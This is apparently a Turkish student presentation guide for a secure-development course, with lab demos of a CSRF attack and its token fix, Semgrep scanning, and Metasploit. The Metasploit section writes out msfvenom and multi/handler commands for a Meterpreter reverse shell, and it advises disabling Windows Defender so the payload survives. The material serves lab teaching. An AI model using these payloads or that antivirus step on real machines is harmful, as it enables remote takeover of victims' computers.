# Secure Software Development - Sunum Projesi
## Metasploit | Veracode (Semgrep) | CSRF

---

## HIZLI KURULUM (Ubuntu VM'de çalıştır)

### 1. Flask Kurulumu
```bash
pip3 install flask
```

### 2. CSRF Demo - Savunmasız Versiyon
```bash
cd csrf_demo
python3 bank_vulnerable.py
# Tarayıcıda: http://localhost:5000
# Kullanıcı: hatice / Şifre: 1234
```

### 3. CSRF Demo - Korumalı Versiyon
```bash
# Yeni terminal aç:
python3 bank_safe.py
# Tarayıcıda: http://localhost:5001
```

### 4. Semgrep Kurulumu ve Tarama
```bash
pip3 install semgrep
cd semgrep_demo
semgrep --config=p/python vulnerable_app.py
semgrep --config=p/security-audit vulnerable_app.py
# Renkli detaylı çıktı için:
semgrep --config=p/python vulnerable_app.py --json | python3 -m json.tool
```

### 5. Metasploit (Kali veya Ubuntu)
```bash
# Kali'de zaten yüklüdür. Ubuntu için:
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall
chmod +x msfinstall && ./msfinstall

msfconsole
```

---

## SUNUM SIRASI (Önerilen)

### Demo 1: CSRF Saldırısı (8-10 dakika)

**Adım 1 — Savunmasız bankayı göster:**
- Terminal: `python3 bank_vulnerable.py`
- Tarayıcıda `localhost:5000` aç
- `hatice / 1234` ile giriş yap, bakiyeyi göster (₺10,000)

**Adım 2 — Saldırgan sayfasını göster:**
- `attacker_page.html` dosyasını tarayıcıda aç (File > Open)
- "Saldırgan bu sahte sayfayı kurbanın görmesi için link gönderdi" de
- "Ödülümü Talep Et" butonuna tıkla

**Adım 3 — Sonucu göster:**
- Bankaya geri dön (localhost:5000)
- Sayfayı yenile — bakiyeden ₺5,000 gitmiş!
- Transfer geçmişinde HACKER IBAN'ı görünüyor

**Adım 4 — Korumalı versiyonu göster:**
- Terminal: `python3 bank_safe.py`
- `localhost:5001` aç, giriş yap
- Formda CSRF Token'ı göster (yeşil kutu)
- attacker_page.html'den tekrar saldır (form action'ı 5001'e değiştir)
- Sonuç: "CSRF Token geçersiz! İstek reddedildi."

---

### Demo 2: Semgrep / SAST Taraması (5-7 dakika)

```bash
cd semgrep_demo
semgrep --config=p/python vulnerable_app.py
```

- Terminal çıktısında SQL Injection, Command Injection, MD5 bulgularını göster
- `vulnerable_app.py` dosyasını editörde aç
- Güvenli vs. güvensiz versiyonu karşılaştır

---

### Demo 3: Metasploit (5-7 dakika)

**VirtualBox Ayarı:**
- Ubuntu (saldırgan) ve Windows 10 VM → her ikisini "Host-Only Adapter" yap
- Ubuntu'da IP öğren: `ip addr show`
- Windows'ta IP öğren: `ipconfig`

**Basit reverse shell demo:**
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=<ubuntu_ip> LPORT=4444 \
  -f exe -o demo_payload.exe
```

```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST <ubuntu_ip>
set LPORT 4444
run
```
- Windows'ta demo_payload.exe çalıştır
- Meterpreter session açılır: `sysinfo`, `screenshot`, `getuid`

**ÖNEMLİ NOT:** Metasploitable2 VM indirirsen daha kolay (hazır savunmasız hedef):
https://sourceforge.net/projects/metasploitable/

---

## SUNUM İPUÇLARI

1. CSRF demosu için iki tarayıcı sekmesi yan yana aç (banka + saldırgan)
2. Terminal font boyutunu büyüt: Edit > Preferences > Font Size: 16
3. Semgrep çıktısını önceden çalıştırıp ekran görüntüsü al (internet bağlantısı gerekmeyebilir)
4. Metasploit demosu için Windows Defender'ı kapat (payload'u siler)

---

## KONULARIN ÖZETI

| Araç | Kategori | Ne Gösteriyor |
|------|----------|---------------|
| Metasploit | Penetration Testing | Exploit → Payload → Session |
| Semgrep/Veracode | SAST | Kaynak kodda güvenlik açığı tespiti |
| CSRF Demo | Web Security | Token'sız form saldırısı + korunma |
